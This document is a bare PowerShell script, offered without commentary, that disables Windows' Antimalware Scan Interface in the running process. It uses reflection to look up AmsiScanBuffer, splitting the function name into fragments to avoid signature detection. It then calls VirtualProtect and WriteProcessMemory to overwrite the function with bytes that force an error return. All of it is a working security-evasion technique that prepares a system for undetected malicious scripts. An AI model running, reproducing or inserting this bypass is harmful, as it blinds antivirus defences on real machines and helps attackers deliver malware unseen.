$unsafeObj = ([AppDomain]::CurrentDomain.GetAssemblies() | ? {$_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')

function getFunctionAddress {
    Param ($moduleName, $string)

    $tmpaddr = $unsafeObj.GetMethod('GetModuleHandle').Invoke($null, @($moduleName))
    $tmp=@()
    $unsafeObj.GetMethods() | ForEach-Object {If($_.Name -eq "GetProcAddress") {$tmp+=$_}}
    $GetProcAddress = $tmp[0]

    $addr = $GetProcAddress.Invoke($null, @($tmpaddr,$string ))
    return $addr
}



function getDelegateType {
    Param (
        [Parameter(Position=0, Mandatory=$True)][Type[]] $argsTypes,
        [Parameter(Position=1)][Type] $retType = [Void]
    )

    # Building a DelegateType (doing it manually to avoid usage of Add-Type)
    ## create a custom assembly and define the module and type inside
    $type = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), [System.Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('InMemoryModule', $false).DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])
    ## set up the constructor
    $type.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $argsTypes).SetImplementationFlags('Runtime, Managed')
    ## sets up the invoke method
    $type.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $retType, $argsTypes).SetImplementationFlags('Runtime, Managed')
    ## invoke the constructor and return the delegation type
    return $type.CreateType()
}

$string = "Am"+"s"+"i"+"Sca"+"nB"+"uf"+"fe"+"r";

$AmsScan = getFunctionAddress "amsi.dll" $string
$AmsScan

$patch = [byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)


$bytes =0;
$old = 0;
$new =0;

$hProcess = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((getFunctionAddress "kernel32.dll" "OpenProcess"), (getDelegateType @([UInt32], [UInt32], [UInt32])([IntPtr]))).Invoke(0x001F0FFF, 0, $PID)
$RW = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((getFunctionAddress "kernel32.dll" "VirtualProtect"), (getDelegateType @([IntPtr], [UIntPtr], [UInt32], [UInt32].MakeByRefType()) ([Bool]))).Invoke($AmsScan, [uint32]$Patch.Length, 4, [ref]$old) 
#$RW
[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((getFunctionAddress "kernel32.dll" "WriteProcessMemory"), (getDelegateType @([IntPtr], [IntPtr], [Byte[]], [UInt32],[UInt32].MakeByRefType()) ([Bool]))).Invoke($hProcess, $AmsScan, $Patch, [uint32]$Patch.Length, [ref]$bytes) 
Write-Output "Bytes Written: $bytes"
[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((getFunctionAddress "kernel32.dll" "VirtualProtect"), (getDelegateType @([IntPtr], [UIntPtr], [UInt32], [UInt32].MakeByRefType()) ([Bool]))).Invoke($AmsScan, [uint32]$Patch.Length, $old, [ref]$new)
